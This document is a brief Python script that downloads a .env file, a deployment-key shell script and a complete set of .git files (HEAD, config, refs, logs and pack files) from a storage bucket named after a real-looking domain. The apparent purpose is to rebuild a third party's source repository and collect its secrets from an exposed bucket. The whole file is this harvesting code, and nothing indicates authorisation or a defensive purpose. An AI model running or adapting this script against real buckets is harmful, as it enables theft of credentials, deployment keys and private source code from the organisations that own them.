import aws,os
B='intro.smartloyalty.work'; base='/root/i82639/intro/.git/'
keys=['.env','deploy-with-key.sh','.git/HEAD','.git/config','.git/packed-refs','.git/refs/heads/develop','.git/refs/heads/main','.git/logs/HEAD','.git/logs/refs/heads/develop','.git/logs/refs/heads/main','.git/objects/pack/pack-f2fc28c598676c566d31f46f3e229e2157b5b198.pack','.git/objects/pack/pack-f2fc28c598676c566d31f46f3e229e2157b5b198.idx','.git/objects/pack/pack-f2fc28c598676c566d31f46f3e229e2157b5b198.rev']
for k in keys:
    o='/root/i82639/intro/'+k
    os.makedirs(os.path.dirname(o),exist_ok=True)
    aws.get(B,k,o)
